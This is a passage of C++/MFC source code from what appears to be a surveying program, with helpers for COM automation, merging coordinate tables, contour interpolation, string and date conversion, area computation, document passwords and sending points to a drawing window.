	    hr = pDisp->GetIDsOfNames(IID_NULL, &ptName, 1, LOCALE_USER_DEFAULT, &dispID);
	    if(FAILED(hr)) {
	    //    sprintf(buf, "IDispatch::GetIDsOfNames(\"%s\") failed w/err 0x%08lx", szName, hr);
			sprintf_s(buf, "IDispatch::GetIDsOfNames(\"%s\") failed w/err 0x%08lx", szName, hr);
			LPSTR psz = (LPSTR)(LPCSTR)buf;
		LPCTSTR lpSTR= CA2T(psz);
        MessageBox(NULL, lpSTR, CA2T("AutoWrap()"), 0x10010);
	        _exit(0);
	        return hr;
	    }
	    
	    // Allocate memory for arguments...
	    VARIANT *pArgs = new VARIANT[cArgs+1];
	    // Extract arguments...
	    for(int i=0; i<cArgs; i++) {
	        pArgs[i] = va_arg(marker, VARIANT);
	    }
	    
	    // Build DISPPARAMS
	    dp.cArgs = cArgs;
	    dp.rgvarg = pArgs;
	    
	    // Handle special-case for property-puts!
	    if(autoType & DISPATCH_PROPERTYPUT) {
	        dp.cNamedArgs = 1;
	        dp.rgdispidNamedArgs = &dispidNamed;
	    }
	    
	    // Make the call!
	    hr = pDisp->Invoke(dispID, IID_NULL, LOCALE_SYSTEM_DEFAULT, autoType, &dp, pvResult, NULL, NULL);
	    if(FAILED(hr)) {
	        sprintf_s(buf, "IDispatch::Invoke(\"%s\"=%08lx) failed w/err 0x%08lx", szName, dispID, hr);
		USES_CONVERSION;
		LPSTR psz = (LPSTR)(LPCSTR)buf;
		LPCTSTR lpSTR= CA2T(psz);
        MessageBox(NULL, lpSTR, CA2T("AutoWrap()"), 0x10010);
	        _exit(0);
	        return hr;
	    }
	    // End variable-argument section...
	    va_end(marker);
	    
	    delete [] pArgs;
	    
	    return hr;
	}

extern "C" void GrowTable(CMSFlexGrid& tTable, CMSFlexGrid& sTable, BOOL trav)
{
	int nRowstT = tTable.GetRows()/*, nColstT = tTable.GetCols()*/;
	int nRowssT = sTable.GetRows()/*, nColstT = sTable.GetCols()*/;
	long northingColtT, eastingColtT, heightColtT;
	long northingColsT, eastingColsT, heightColsT;

	int rs, rt, n = 0,ri = 0, *pInt = NULL;
	CString str;
	if(trav)
	{
	str.Format(IDS_NORTHING_HEADER);
	northingColtT = GetHeaderCol(&tTable, str, 0L);
	northingColsT = 11;
	str.Format(IDS_EASTING_HEADER);
	eastingColtT = GetHeaderCol(&tTable, str, 0L);
	eastingColsT = 12;
	str.Format(IDS_HEIGHT_HEADER);
	heightColsT = GetHeaderCol(&sTable, str, 0L);
	ri = 3;
	}
	else
	{
	// get headers
	str.Format(IDS_NORTHING_HEADER);
	northingColtT = GetHeaderCol(&tTable, str, 0L);
	northingColsT = GetHeaderCol(&sTable, str, 0L);
	str.Format(IDS_EASTING_HEADER);
	eastingColtT = GetHeaderCol(&tTable, str, 0L);
	eastingColsT = GetHeaderCol(&sTable, str, 0L);
	str.Format(IDS_HEIGHT_HEADER);
	heightColtT = GetHeaderCol(&tTable, str, 0L);
	heightColsT = GetHeaderCol(&sTable, str, 0L);
	}
	pInt = new int[nRowssT];
    
	if(nRowstT == 0)// target table empty, copy essentials
	{
		for(rs = ri; rs < nRowssT; rs++)
		{
			tTable.SetTextMatrix(rs, 0L, sTable.GetTextMatrix(rs, 0L));//pointID
			// copy Z, N, E
			if(!sTable.GetTextMatrix(rs, heightColsT).IsEmpty() && !trav)
				tTable.SetTextMatrix(rs, heightColtT, sTable.GetTextMatrix(rs, heightColsT));
			if(!sTable.GetTextMatrix(rs, northingColsT).IsEmpty())
				tTable.SetTextMatrix(rs, northingColtT, sTable.GetTextMatrix(rs, northingColsT));
			if(!sTable.GetTextMatrix(rs, eastingColsT).IsEmpty())
				tTable.SetTextMatrix(rs, eastingColtT, sTable.GetTextMatrix(rs, eastingColsT));
		}
		return;
	}

	for(rs = ri; rs < nRowssT; rs++)
	{
        for(rt = 1; rt < nRowstT; rt++)
		{
			if(tTable.GetTextMatrix(rs, 0L) == sTable.GetTextMatrix(rt, 0L))// same point name
			{// copy Z, N, E
				if(!sTable.GetTextMatrix(rs, heightColsT).IsEmpty() && !trav)
					tTable.SetTextMatrix(rt, heightColtT, sTable.GetTextMatrix(rs, heightColsT));
				if(!sTable.GetTextMatrix(rs, northingColsT).IsEmpty())
					tTable.SetTextMatrix(rt, northingColtT, sTable.GetTextMatrix(rs, northingColsT));
				if(!sTable.GetTextMatrix(rs, eastingColsT).IsEmpty())
					tTable.SetTextMatrix(rt, eastingColtT, sTable.GetTextMatrix(rs, eastingColsT));
				pInt[n] = rs;
				n++;
			}
		}
	}
	// n is total number of inserted source points(rs) 
	if(n < nRowssT)// not all points are used 
	{
		int* newInts = new int[n];
		memcpy(newInts, pInt, sizeof(int) * n);
		delete[] pInt;
		pInt = newInts;

		for(rs = ri; rs < nRowssT; rs++)
		{

			if(!ItsInArray(pInt, rs))
			{
				tTable.SetRows(tTable.GetRows() + 1);
				rt = tTable.GetRows() + 1;
				{// copy Z, N, E
				if(!sTable.GetTextMatrix(rs, heightColsT).IsEmpty() && !trav)
					tTable.SetTextMatrix(rt, heightColtT, sTable.GetTextMatrix(rs, heightColsT));
				if(!sTable.GetTextMatrix(rs, northingColsT).IsEmpty())
					tTable.SetTextMatrix(rt, northingColtT, sTable.GetTextMatrix(rs, northingColsT));
				if(!sTable.GetTextMatrix(rs, eastingColsT).IsEmpty())
					tTable.SetTextMatrix(rt, eastingColtT, sTable.GetTextMatrix(rs, eastingColsT));
				}
			}
		}
	}
	delete[] pInt;
}

extern "C" void GetContourPoints(CMSFlexGrid& table, int& sRow, int& cV, CPoint3d* point3d, int& nPoints)
{

	//function interpolates the line of a contour value at point = sPoint
	//input
	// grid table 
	// sRow = point number in the grid corresponding to row of table
	// cV, contourValue = contour line to draw
	// output
	// point3d contains the coordinates of the line
	// nPoints is the number of points in the line
	double x, y, z, x1, y1, z1;
	int nRows = table.GetRows(), nCols = table.GetCols();

	CString str, string = _T("");
	long northingCol, eastingCol, heightCol;
	str.Format(IDS_NORTHING_HEADER);
	northingCol = GetHeaderCol(&table, str, 0L);
	str.Format(IDS_EASTING_HEADER);
	eastingCol = GetHeaderCol(&table, str, 0L);
	str.Format(IDS_HEIGHT_HEADER);
	heightCol = GetHeaderCol(&table, str, 0L);


//	point3d = new CPoint3d[];
	nPoints = 0;
	CDms dms;
	x = s2d(table.GetTextMatrix(sRow, northingCol));
	y = s2d(table.GetTextMatrix(sRow, eastingCol));
	z = s2d(table.GetTextMatrix(sRow, heightCol));

	CGeometry gm;
	BOOL p1 = FALSE, p2 = FALSE;
	double l, b, d, g, v1, v2; 
	// 1st quad points
	if(sRow - 1 > 0)// left
	{
		x1 = s2d(table.GetTextMatrix(sRow - 1, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow - 1, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow - 1, heightCol));

		v1 = min(z, z1);// get lower grid point
		v2 = max(z, z1);//     upper grid point
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z)/d;// height graient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
			p1 = TRUE;
		}
	}

	if(sRow - nCols > 0)// above
	{
		x1 = s2d(table.GetTextMatrix(sRow - nCols, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow - nCols, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow - nCols, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;// height graient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		p2 = TRUE;
		}
	}

	if(p1 && p2)// diagonal
	{
		x1 = s2d(table.GetTextMatrix(sRow - nCols - 1, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow - nCols - 1, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow - nCols - 1, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;// height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		}
	}
	
	p1 = FALSE; p2 = FALSE;
	// 2nd quad points
	if(sRow + 1 > 0)// right
	{
		x1 = s2d(table.GetTextMatrix(sRow + 1, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow + 1, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow + 1, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;// height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		p1 = TRUE;
		}
	}
	
	if(sRow - nCols > 0)// above
	{
		x1 = s2d(table.GetTextMatrix(sRow - nCols, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow - nCols, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow - nCols, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;// height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		p2 = TRUE;
		}
	}

	if(p1 && p2)// diagonal
	{
		x1 = s2d(table.GetTextMatrix(sRow - nCols + 1, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow - nCols + 1, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow - nCols + 1, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;//height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		}
	}
	
	p1 = FALSE; p2 = FALSE;
	// 3rd quad points
	if(sRow + 1 > 0)// right
	{
		x1 = s2d(table.GetTextMatrix(sRow + 1, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow + 1, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow + 1, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;//height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
			p1 = TRUE;
		}
	}
	
	if(sRow + nCols > 0)// below
	{
		x1 = s2d(table.GetTextMatrix(sRow + nCols, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow + nCols, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow + nCols, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;//height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		p2 = TRUE;
		}
	}

	if(p1 && p2)// diagonal
	{
		x1 = s2d(table.GetTextMatrix(sRow + nCols + 1, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow + nCols + 1, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow + nCols + 1, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;//height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		}
	}
	
	p1 = FALSE; p2 = FALSE;
	// 4TH quad points
	if(sRow - 1 > 0)// left
	{
		x1 = s2d(table.GetTextMatrix(sRow - 1, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow - 1, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow - 1, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;//height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		p1 = TRUE;
		}
	}

	if(sRow + nCols > 0)// below
	{
		x1 = s2d(table.GetTextMatrix(sRow + nCols, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow + nCols, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow + nCols, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;//height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		p2 = TRUE;
		}
	}

	if(p1 && p2)// diagonal
	{
		x1 = s2d(table.GetTextMatrix(sRow + nCols + 1, northingCol));
		y1 = s2d(table.GetTextMatrix(sRow + nCols + 1, eastingCol));
		z1 = s2d(table.GetTextMatrix(sRow + nCols + 1, heightCol));
		v1 = min(z, z1);// lower grid height
		v2 = max(z, z1);// higher grid height
		if(v1 < cV && v2 > cV)
		{
			b = gm.BearingFromXY(x1, y1, x, y);
			d = gm.DistanceFromXY(x1, y1, x, y);
			g = (z1 - z) / d;//height gradient
			l = (cV - z) / g;// distance of cV from point

			point3d[nPoints].xx = x + l*sin(b);
			point3d[nPoints].yy = y + l*cos(b);
			point3d[nPoints].zz = cV;
			point3d++;
			nPoints++;
		}
	}
}

extern "C" void SelectColumn(CMSFlexGrid& table, CWordArray& wArray)
{
	CStringArray strArray;
	CWordArray tArray;
	int i, nCols = table.GetCols();
	strArray.SetSize(nCols);
	tArray.SetSize(nCols);

	for( i = 0; i < nCols; i++)
	{
		strArray[i] = table.GetTextMatrix(0L, i);
		tArray[i] = (int)wArray[i + nCols + 1];
	}

	CPrintingColumns cs(strArray, tArray);
	if(cs.DoModal() == IDOK)
	{
		for(i = 0; i < nCols; i++)
		{
		wArray[i + nCols + 1] = (int)cs.m_colsels[i];
		}
		wArray[nCols] = s2i(cs.m_RowsPerPage);
	}
}

extern "C" void HeaderStrings(CStringArray& sArray, BOOL bHeader)
{
	CHFString hfs;
	hfs.m_bHeader = bHeader;
	hfs.SetHFItems(sArray);
	if(hfs.DoModal() == IDOK)
	{
		sArray.Copy(hfs.m_strHFItems);
	//	int nNew = hfs.m_strHFItems.GetSize();
	//	int nOld = sArray.GetSize();
	//	if(nOld == nNew)
	//		return;
	//	sArray.SetSize(nNew);
	//	for(int i = nOld; i < nNew; i++)
	//		sArray[i] = hfs.m_strHFItems[i];
	}
}

extern "C" void MenuPopUp(CMenu& popup)
{
	//popup menu
	CString str;
	popup.CreatePopupMenu();
	//to transfer to drawing platform
	str.Format(IDS_WRITE_TO_BLOCK);
	popup.AppendMenu(MF_ENABLED,ID_PROCESS_PICK,str);
	str.Format(ID_CHANGE_BLOCK_TITLE);
	popup.AppendMenu(MF_ENABLED,ID_EDIT_NEWBLOCK,str);
	str.Format(IDS_CHANGE_PLOT_TITLE);
	popup.AppendMenu(MF_ENABLED,ID_EDIT_NEWPLOT,str);
	// tools
	str.Format(IDS_CALCULATOR);
	popup.AppendMenu(MF_ENABLED,ID_TOOLS_CALCULATOR,str);
	//register
	str.Format(IDS_WRITE_TO_REGISTER);
	popup.AppendMenu(MF_ENABLED,ID_PROCESS_REGISTER,str);
	//processing
	str.Format(IDS_AREA_REVERSE);
	popup.AppendMenu(MF_ENABLED,ID_PROCESS_AREA_INVERSE,str);
	popup.AppendMenu(MF_SEPARATOR);
	// table editing
	str.Format(IDS_ADDROW);
	popup.AppendMenu(MF_ENABLED,ID_EDIT_ADDROW,str);
	str.Format(IDS_RECOMPUTE);
	popup.AppendMenu(MF_ENABLED,ID_EDIT_RECOMPUTE,str);
	str.Format(IDS_MOVEROWS);
	popup.AppendMenu(MF_ENABLED,ID_EDIT_MOVEROW,str);
	str.Format(IDS_EDIT_TAGASRAY);
	popup.AppendMenu(MF_ENABLED,ID_EDIT_TAGASRAY,str);
	str.Format(IDS_INPUTBOX);
	popup.AppendMenu(MF_ENABLED,ID_VIEW_INPUTBOX,str);
}

extern "C" void WINAPI MoveTableItem(CMSFlexGrid& table, CWordArray& rows)
{
	CMoveTableItems mti;
	CString str = _T("");// to insert a starting row
	int nr = rows.GetSize();// number of rows to move
	long col, row = table.GetRow();// move 1st to current row
	VARIANT vtIndex;

	if(nr >= 1)
	{
		if(row == rows[0])
			return;// destination row to differ from 1st row to move
		for(int i = 0; i < nr; i++)
		{// for every row in rows
			for(col = 0; col < table.GetCols(); col++)
				str+=table.GetTextMatrix((long)rows[i], col) +"\t";
		// add an item to current table at row
			vtIndex.lVal = row;
			vtIndex.vt = VT_I4;
			table.AddItem(str, vtIndex);
			table.RemoveItem((long)rows[i] + 1);
			row++;
			str.Empty();
		}
	}
	else 
	{
	if(mti.DoModal() == IDOK)
	{
		if(mti.m_MoveRowTo == mti.m_RowFro)
			return;// destination row to differ from 1st row to move
		for(long i = mti.m_RowFro; i <= mti.m_RowEnd; i++)
		{// for every row in rows
			for(col = 0; col < table.GetCols(); col++)
				str+=table.GetTextMatrix(i, col) +"\t";
		// add an item to current table at row
			vtIndex.lVal = mti.m_MoveRowTo;
			vtIndex.vt = VT_I4;
			table.AddItem(str, vtIndex);
			table.RemoveItem(i + 1);
			mti.m_MoveRowTo++;
			str.Empty();
		}
	}
	}
}

extern "C" void Date2Str(CTime t, CString& s)
{
	s.Format(IDS_TIMESTRING, t.GetYear(), t.GetMonth(),
		t.GetDay(), t.GetHour(), t.GetMinute(), t.GetSecond());
}
extern "C" VARIANT s2v(CString str)
{
	VARIANT vBlock;
	BSTR bstr = str.AllocSysString();
	vBlock.pbstrVal = &bstr;
	return vBlock;
}
extern "C" BSTR s2bstr(CString str)
{
	BSTR bstr = str.AllocSysString();
	return bstr;
}

extern "C" void Str2Date(CString s, CTime& t)
{
	int year = 1990, month = 1, day = 1, hour = 0, minute = 0, second = 0, index =0;
	if(!s.IsEmpty())
	{
	index = s.Find(' ');
	year = s2i(s.Left(index));
	s = s.Right(s.GetLength() - index - 1);

	index = s.Find(' ');
	month = s2i(s.Left(index));
	if(month <= 0 || month > 12)
		month = 1;
	s = s.Right(s.GetLength() - index - 1);

	index = s.Find(' ');
	day = s2i(s.Left(index));
	if(day <= 0 || day > 31)
		day = 1;
	s = s.Right(s.GetLength() - index - 1);

	index = s.Find(' ');
	hour = s2d(s.Left(index));
	s = s.Right(s.GetLength() - index - 1);

	index = s.Find(' ');
	minute = s2i(s.Left(index));
	s = s.Right(s.GetLength() - index - 1);

	second = s2i(s);
	}

	CTime time(year, month, day, hour, minute, second);
	t = time;
}
extern "C" double Str2Dbl(CString strInput)
{
	char * ch;
	double dValue = strtod((char*)strInput.GetBuffer(strInput.GetLength()), &ch);
	strInput.ReleaseBuffer();
	return dValue;

}
extern "C" int Str2Int(CString strInput)
{
	char * ch;
	int dValue = strtol((char*)strInput.GetBuffer(strInput.GetLength()), &ch, 10);
	strInput.ReleaseBuffer();
	return dValue;

}
extern "C" LPCWSTR s2W(CString cs)
{
		LPSTR psz = (LPSTR)(LPCSTR)cs.GetBuffer();
		return CA2W(psz);
}
extern "C" LPWSTR ST2W(CString str)
    {
 		LPSTR psz = (LPSTR)(LPWSTR)str.GetBuffer();
		return LPWSTR(psz);
   }
extern "C" LPCTSTR f2s(float fInput)
{
	CString s;
	s.Format(_T("%f"), fInput);
	s.Trim();
	LPCTSTR lpSTR = (LPCTSTR)s;
	return lpSTR;

}
extern "C" LPCTSTR d2s(double dInput)
{
	CString s;
	s.Format(_T("%f"), dInput);
	s.Trim();
	LPCTSTR lpSTR = (LPCTSTR)s;
	return lpSTR;

}
extern "C" double s2d(CString strInput)
{
	double dValue = _tstof((wchar_t *)strInput.GetBuffer());
	return dValue;

}
extern "C" float s2f(CString strInput)
{
	float dValue = _tstof((wchar_t *)strInput.GetBuffer());
	return dValue;

}
extern "C" int s2i(CString strInput)
{
	int dValue;
	dValue = _tstoi((wchar_t *)strInput.GetBuffer());
	return dValue;

}
extern "C" int i2str(int intInput, CString& rStr)
{
	CString str;
	str.Format(_T("%d"), intInput);
	str.Trim();
	rStr = str;
	return str.GetLength();
};
extern "C" LPCTSTR  i2s(int intInput)
{
	CString str;
	if(_UNICODE)
	    str.Format(L"%d", intInput);
	else
	{
		str.Format(_T("%d"), intInput);
	}
	str.Trim();
	LPCTSTR lpSTR= (LPCTSTR)str.GetString();
	return lpSTR;

}
extern "C" BOOL WINAPI WriteTableWO(CMSFlexGrid& table, CCellState* pObj, BOOL editlock)
{
	if (pObj->CellRow >= table.GetRows()  || pObj->CellCol >= table.GetCols() )
		return FALSE;

	if (!editlock)
	{
		table.SetRow(pObj->CellRow);
		table.SetCol(pObj->CellCol);
		table.SetCellBackColor(pObj->CellBackCol);
		table.SetCellBackColor(pObj->CellForeCol);
		table.SetText(pObj->CellText);
	}
	return TRUE;
}
extern "C" void WriteTable(CMSFlexGrid& table, long r, long c, CString s, BOOL editlock, BOOL bFinal)
{
	if (!editlock)
	{
		table.SetRow(r);
		table.SetCol(c);
		table.SetCellBackColor(vbWhite);
		table.SetCellForeColor(vbBlack);
		if (bFinal)
		{
			table.SetCellForeColor(vbRed);
		}
		table.SetText(s);
	}
}
// computes area from a CMSFlexGrid (grid) at long FroRow, long ToRow, long ycol, long xcol
extern "C" double Area(CMSFlexGrid& grid, long FroRow, long ToRow, long ycol, long xcol)
{
// computes area of tabular coordinates
// from FroRow to ToRow
// x-coordinate column xcol
// y-coordinate column ycol

	double area, a1, a2;
	a1 = s2d(grid.GetTextMatrix(ToRow, xcol)) * s2d(grid.GetTextMatrix(FroRow, ycol));
	a2 = s2d(grid.GetTextMatrix(ToRow, ycol)) * s2d(grid.GetTextMatrix(FroRow, xcol));
	area = (a1 - a2) / 2.0;
	for(long j = FroRow; j < ToRow; j++)
	{
	a1 = s2d(grid.GetTextMatrix(j, xcol)) * s2d(grid.GetTextMatrix(j + 1, ycol));
	a2 = s2d(grid.GetTextMatrix(j, ycol)) * s2d(grid.GetTextMatrix(j + 1, xcol));
    area += (a1 - a2) / 2.0;
	}
    return fabs(area);
}

extern "C" void SetDocaccess(CStringArray& nameList, BOOL& ViewLock, BOOL& PrintLock, BOOL& EditLock)
{
	CDocAccess da;
	da.SetNames(nameList);
	da.m_DocPLock = PrintLock;// lock doc for printing
	da.m_DocOpen = ViewLock;// password for accessibility
	da.m_DocLock = EditLock;// lock for editing
	if(da.DoModal() == IDOK)
	{
	PrintLock = da.m_DocPLock;// lock doc for printing
	ViewLock = da.m_DocOpen;// password for accessibility
	EditLock = da.m_DocLock;// lock for editing
	nameList.Copy(da.m_names);
	nameList.FreeExtra();
	}
}
extern "C" BOOL CheckOpenPermission(CStringArray& nameList, BOOL OpenPermission)
{
	// return 1 if doc open allowed
	// Open permission is true for password entry to document
	if(OpenPermission)
	{
		CString s;
		CPassWord pw;
		if(pw.DoModal() == 0)
		{
			s = pw.m_Names + pw.m_PassWord;
			for(int i = 0; i < nameList.GetSize(); i++)
				if(nameList[i] == s)
					return 1;
				else
				{
					AfxMessageBox(IDS_ACCESS_WARNING);
					return 0;
				}
		}
	}
	return 1;
}
extern "C" void SendToDrawingT(CMSFlexGrid& table,  HWND hDrawing, CWnd* pWnd, int PlotType, int dStart, bool dest)
{// send traverse computation to drawing
	
	CWordArray rows;
	bool bPoints = SelectedRows(table, &rows) > 0; // rows will either be selected or not
	int nPoints = bPoints? rows.GetSize() : table.GetRows();
	int ds = bPoints? 0: dStart;// if working through selected rows start index at 0 else start at row = dStart
	int usedPoints = 0;
	CPoint3d* p3d = new CPoint3d[nPoints];
	CString str;

	int ri = 1;

	for(int i = ds; i < nPoints; i = i+(bPoints? 1:3))// if rows are selected increament by 1 else by 3
	{
		long row = bPoints? rows[i]: i;
		CString s1 = table.GetTextMatrix(row, 1); s1.Trim();// point id
		CString s2 = table.GetTextMatrix(row, 11); s2.Trim();// northing
		CString s3 = table.GetTextMatrix(row, 12); s3.Trim();// easting
		p3d[usedPoints].yy = s2d(s2);
		p3d[usedPoints].xx = s2d(s3);
		p3d[usedPoints].pointId = s1;
		usedPoints++;
	}
		EData* dd = new EData();
		dd->flags.sInt = usedPoints;
		dd->DInteger.high = (int)dest;
		dd->DInteger.low = PlotType;
		COPYDATASTRUCT cds;
		cds.cbData = usedPoints * sizeof(CPoint3d);
		cds.dwData = (ULONG)dd;
		cds.lpData = p3d;
		LPARAM lParam = (LONG)&cds;
		WPARAM wParam = (LONG)hDrawing;
/*
		if((int)hDrawing == -1)
		{
			AfxMessageBox(IDS_NODRAWING_YET);
			delete[] p3d;
			delete dd;
		}
		else*/
			pWnd->FromHandle(hDrawing)->SendMessage(WM_COPYDATA, wParam, lParam);
	
		delete[] p3d;
		delete dd;
}
extern "C" void SendToDrawingG(CMSFlexGrid& table,  HWND hDrawing, CWnd* pWnd, int PlotType, int dStart, bool dest)
{// send serial data to drawing
	CWordArray rows;
	bool bPoints = SelectedRows(table, &rows) > 0; // rows will either be selected or not
	int nPoints = bPoints? rows.GetSize() : table.GetRows();
	int ds = bPoints? 0: dStart;// start at dStart for selected rows or at 0 for whole table
	int usedPoints = 0;
	CPoint3d* p3d = new CPoint3d[nPoints];
	CString str;

	for(int i = ds; i < nPoints; i++)
	{
		long row = bPoints? rows[i]: i;
		CString s1 = table.GetTextMatrix(row, 0); s1.Trim();// point id
		CString s2 = table.GetTextMatrix(row, 3); s2.Trim();// northing
		CString s3 = table.GetTextMatrix(row, 4); s3.Trim();// easting
		BOOL f0 = s1.IsEmpty() || (s1.CompareNoCase(_T("Point Id"))== 0);// point id
		BOOL f1 = s2.IsEmpty() || (s2.CompareNoCase(_T("Northing"))== 0);// northing
		BOOL f2 = s3.IsEmpty() || (s3.CompareNoCase(_T("Easting"))== 0);// easting
		BOOL RowIsEmpty =  f0 | f1 | f2;
		if(RowIsEmpty)
			continue;
		p3d[usedPoints].yy = s2d(s2);
		p3d[usedPoints].xx = s2d(s3);
		p3d[usedPoints].pointId = s1;
		usedPoints++;
	}
		EData* dd = new EData();
		dd->flags.sInt = usedPoints;
		dd->DInteger.high = (int)dest;
		dd->DInteger.low = PlotType;
		COPYDATASTRUCT cds;
		cds.cbData = usedPoints * sizeof(CPoint3d);
		cds.dwData = (ULONG)dd;
		cds.lpData = p3d;
		LPARAM lParam = (LONG)&cds;
		WPARAM wParam = (LONG)hDrawing;
/*
		if((int)hDrawing == -1)
		{
			AfxMessageBox(IDS_NODRAWING_YET);
			delete[] p3d;
			delete dd;
		}
		else*/
			pWnd->FromHandle(hDrawing)->SendMessage(WM_COPYDATA, wParam, lParam);
	
		delete[] p3d;
		delete dd;
}
extern "C" void SendToDrawingA(CMSFlexGrid& table, HWND hDrawing, CWnd* pWnd, int PlotType, int dStart, bool dest)
{// send alignment to drawing
	 
	CWordArray rows;
	bool bPoints = SelectedRows(table, &rows) > 0; // rows will either be selected or not
	int nPoints = bPoints? rows.GetSize() : table.GetRows();
	int ds = bPoints? 0: dStart;
	int usedPoints = 0;
	CPoint3d* p3d = new CPoint3d[nPoints];
	CString str;
	int newPlotStart = 1, newPlotPoints = 0;// No of points in a parcel
	for(int i = ds; i < nPoints; i++)
	{
		long row = bPoints? rows[i]: i;
		CString s1 = table.GetTextMatrix(row, 1); s1.Trim();// point id
		CString s2 = table.GetTextMatrix(row, 3); s2.Trim();// northing
		CString s3 = table.GetTextMatrix(row, 4); s3.Trim();// easting
		BOOL f0 = s1.IsEmpty() || (s1.CompareNoCase(_T("Pillar No."))== 0);// point id
		BOOL f1 = s2.IsEmpty() || (s2.CompareNoCase(_T("Northing"))== 0);// northing
